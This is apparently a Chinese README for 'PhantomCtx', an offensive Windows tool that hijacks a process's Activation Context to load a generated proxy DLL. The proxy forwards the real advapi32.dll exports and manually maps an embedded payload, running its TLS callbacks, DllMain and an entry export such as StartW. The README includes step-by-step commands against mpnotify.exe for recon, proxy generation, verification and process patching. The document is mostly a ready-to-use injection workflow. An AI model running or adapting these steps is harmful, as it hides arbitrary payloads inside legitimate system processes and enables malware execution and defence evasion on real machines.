保留原作者 Activation Context劫持主线，新增原生x64 PE 门禁/代理分析/生成/验证/内嵌载荷启动

## 主要能力

- `recon`：查看目标或运行中进程的 AC 重定向和已加载模块。
- `gate`：不启动目标，静态检查载荷是否为兼容的原生 x64 PE。
- `proxy analyze`：解析目标导入、原始 DLL 导出、forwarder 和依赖闭包。
- `proxy generate`：生成 `.def`、bootstrap、`RCDATA` 资源、代理 DLL 和 manifest。
- `proxy verify`：逐项验证代理导出是否转发到随机命名的原始 DLL。
- `spawn` / `runtime`：对挂起进程或运行中进程执行 AC 替换。
- 内嵌载荷：生成的代理在进程内手工映射载荷，调用 TLS 回调和 `DllMain`，再显式调用入口导出（如 `StartW`）。
- 测试证据：结果写入 `tests/results/*.json`。

## 构建


```bat
compile.bat
```

输出为 `x64\PhantomCtx.exe`。`proxy generate` 还要求 PATH 中能定位 `cl.exe`、`lib.exe` 和 `rc.exe`。

## 快速使用

```bat
:: 侦察目标
PhantomCtx.exe -m recon -s spawn -p %SystemRoot%\System32\mpnotify.exe

:: 载荷兼容性门禁
PhantomCtx.exe -m gate -p %SystemRoot%\System32\mpnotify.exe -d advapi32.dll --dll-path .\payload.dll

:: 分析目标导入与依赖闭包
PhantomCtx.exe -m proxy -s analyze -p %SystemRoot%\System32\mpnotify.exe -d advapi32.dll

:: 生成代理和随机命名的原始 DLL staging 副本
PhantomCtx.exe -m proxy -s generate -p %SystemRoot%\System32\mpnotify.exe -d advapi32.dll ^
  --original-dll %SystemRoot%\System32\advapi32.dll --payload .\payload.dll ^
  --entry StartW --out-dir .\proxy

:: 验证代理导出
PhantomCtx.exe -m proxy -s verify -p %SystemRoot%\System32\mpnotify.exe -d advapi32.dll ^
  --dll-path .\proxy\advapi32.dll

:: 对挂起目标执行 AC 替换
PhantomCtx.exe -m spawn -s patch-entry -p %SystemRoot%\System32\mpnotify.exe ^
  -d advapi32.dll --dll-path .\proxy\advapi32.dll
```

## 测试

```bat
cmd /c tests\run_gate_tests.cmd
cmd /c tests\run_proxy_cli_contract_tests.cmd
cmd /c tests\run_wp2_a2_mpnotify_advapi32.cmd
```


